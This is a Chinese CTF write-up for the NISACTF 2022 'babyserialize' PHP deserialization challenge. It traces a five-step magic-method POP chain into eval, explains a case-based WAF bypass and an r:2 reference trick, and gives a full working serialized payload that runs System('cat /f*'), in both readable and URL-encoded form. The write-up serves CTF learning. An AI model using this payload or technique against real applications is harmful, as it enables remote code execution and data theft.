---
title: "[NISACTF 2022] babyserialize：__wakeup→__call→__set→__toString→__invoke 五环 POP 链打到 eval"
date: 2026-12-14 20:50:00 +0800
categories: [CTF竞赛]
tags: [PHP反序列化, POP链, 魔术方法, __invoke, 引用绕过, waf绕过, NISACTF]
---

一道把五个魔术方法串成完整 POP 链打 eval RCE 的经典题。unserialize($_GET[ser]) 之后一层层自动触发：最外层 TianXiWei 的 __wakeup 调 $this->ext->nisa($this->x)，ext 指向 Ilovetxw 没有 nisa 方法触发 __call，__call 里 $this->huang->fun=$arg[0] 给 four 的 private 属性赋值触发 __set，__set 里 if($this->fun="sixsixsix") 是赋值恒为真、调 strtolower($this->a) 把对象当字符串触发 Ilovetxw::__toString，后者 $bb=$this->su; return $bb() 把 NISA 对象当函数调用触发 __invoke，最终 @eval($this->txw4ever) 拿到 RCE。文章用一张八步触发链图把每一环「哪个对象→触发哪个方法→执行什么语句」标全，再讲三个关键绕过：NISA 的 fun 设为空串跳过 hint() 的 die；waf 只拦小写 system，用大小写不敏感的 System('cat /f*') 绕过；four->a 必须用 r:2 引用 ext 指向的同一个 Ilovetxw 对象（我用两个独立对象构造时链始终不触发，换单对象 + r:2 一次成功）。最后给出可读版和 URL 编码版最终 payload，并标注 \x00four\x00fun 私有属性在传参时要写成 %00four%00fun。
```
 <?php
include "waf.php";
class NISA{
    public $fun="show_me_flag";
    public $txw4ever;
    public function __wakeup()
    {
        if($this->fun=="show_me_flag"){
            hint();
        }
    }

    function __call($from,$val){ //$from :被调用的方法名 //$val：传入的参数数组
        $this->fun=$val[0];  //将第一个参数赋值给 fun
    }

    public function __toString()
    {
        echo $this->fun;
        return " ";
    }
    public function __invoke()
    {
        checkcheck($this->txw4ever);
        @eval($this->txw4ever);
    }
}

class TianXiWei{
    public $ext;
    public $x;
    public function __wakeup()
    {
        $this->ext->nisa($this->x);
    }
}

class Ilovetxw{
    public $huang;
    public $su;

    public function __call($fun1,$arg){
        $this->huang->fun=$arg[0];
    }

    public function __toString(){
        $bb = $this->su;
        return $bb();
    }
}

class four{
    public $a="TXW4EVER";
    private $fun='abc';

    public function __set($name, $value)
    {
        $this->$name=$value;
        if ($this->fun = "sixsixsix"){
            strtolower($this->a);//将字符串转换成小写
        }
    }
}

if(isset($_GET['ser'])){
    @unserialize($_GET['ser']);
}else{
    highlight_file(__FILE__);
}

//func checkcheck($data){
//  if(preg_match(......)){
//      die(something wrong);
//  }
//}

//function hint(){
//    echo ".......";
//    die();
//}
?>
```
## 完整调用链
- TianXiWei::__wakeup()反序列化自动触发。```$this->ext->nisa($this->x);
```
  ```
$this->ext->nisa($this->x);
  ```
- Ilovetxw::__call()ext 是 Ilovetxw，nisa 不存在，触发 __call。```$this->huang->fun=$arg[0];
```
  ```
$this->huang->fun=$arg[0];
  ```
- four::__set()huang 是 four，fun 是 private 属性，外部赋值触发 __set。```strtolower($this->a);
```
  ```
strtolower($this->a);
  ```
- Ilovetxw::__toString()four 的 a 是另一个 Ilovetxw 对象，触发字符串转换。```return $bb();
```
  ```
return $bb();
  ```
- NISA::__invoke()Ilovetxw 的 su 是 NISA 对象，被当成函数调用。```checkcheck($this->txw4ever);
@eval($this->txw4ever);
```
  ```
checkcheck($this->txw4ever);
@eval($this->txw4ever);
  ```
## 触发链（从上到下）
```
① unserialize($_GET['ser'])
    │
    │  最外层对象是 TianXiWei
    ▼
② TianXiWei::__wakeup()
    │  执行: $this->ext->nisa($this->x)
    │  （ext 指向一个 Ilovetxw 对象，Ilovetxw 没有 nisa 方法）
    ▼
③ Ilovetxw::__call('nisa', [$this->x])
    │  执行: $this->huang->fun = $arg[0]        ← $arg[0] = TianXiWei 的 $x
    │  （huang 指向一个 four 对象，four 的 fun 是 private）
    ▼
④ four::__set('fun', $value)                    ← 给 private 属性赋值，触发 __set
    │  执行: $this->fun = $value（赋的是 $arg[0]）
    │        然后 if($this->fun = "sixsixsix"){ strtolower($this->a); }
    │        ← 注意这里是【赋值】不是比较，条件恒为真
    │  （$this->a 指向一个 Ilovetxw 对象）
    ▼
⑤ strtolower(Ilovetxw对象)                      ← 对象被当字符串用
    ▼
⑥ Ilovetxw::__toString()
    │  执行: $bb = $this->su;  return $bb();
    │  （su 指向一个 NISA 对象）
    ▼
⑦ $bb()  →  NISA 对象被当函数调用
    ▼
⑧ NISA::__invoke()
    │  执行: checkcheck($this->txw4ever);
    │        @eval($this->txw4ever);             ← RCE 在这里
    ▼
⑨ 执行 eval 里的代码 → 读 flag
```
### 三个关键绕过
- 绕过 hint()：NISA 的 `fun` 不能是 `"show_me_flag"`（否则 `__wakeup` 调 `hint()` 直接 die）。把 `fun` 设为 `""`。
- 绕过 checkcheck（waf）：`eval` 前过 waf，直接写  system  会被拦。用 System('cat /f*') —— PHP 函数名大小写不敏感，但 waf 的正则只拦了小写 `system`。
- r:2  引用（最容易踩的坑）：`four->a` 必须用 r:2  引用 `ext` 指向的同一个 Ilovetxw 对象（该对象同时带 `huang=four` 和 `su=NISA`）。我一开始用两个独立的 Ilovetxw 对象构造，链始终不触发；换成单对象 + `r:2` 引用后一次成功。
### 最终 payload
```
O:9:"TianXiWei":2:{s:3:"ext";O:8:"Ilovetxw":2:{s:5:"huang";O:4:"four":2:{s:1:"a";r:2;s:9:"\x00four\x00fun";s:3:"abc";}s:2:"su";O:4:"NISA":2:{s:3:"fun";s:0:"";s:8:"txw4ever";s:18:"System('cat /f*');";}}s:1:"x";N;}
```
（注意 `\x00four\x00fun` 是真实 NUL 字节，URL 传参时是 `%00four%00fun`）
```
O%3A9%3A%22TianXiWei%22%3A2%3A%7Bs%3A3%3A%22ext%22%3BO%3A8%3A%22Ilovetxw%22%3A2%3A%7Bs%3A5%3A%22huang%22%3BO%3A4%3A%22four%22%3A2%3A%7Bs%3A1%3A%22a%22%3Br%3A2%3Bs%3A9%3A%22%00four%00fun%22%3Bs%3A3%3A%22abc%22%3B%7Ds%3A2%3A%22su%22%3BO%3A4%3A%22NISA%22%3A2%3A%7Bs%3A3%3A%22fun%22%3Bs%3A0%3A%22%22%3Bs%3A8%3A%22txw4ever%22%3Bs%3A18%3A%22System%28%27cat%20%2Ff%2A%27%29%3B%22%3B%7D%7Ds%3A1%3A%22x%22%3BN%3B%7D
```
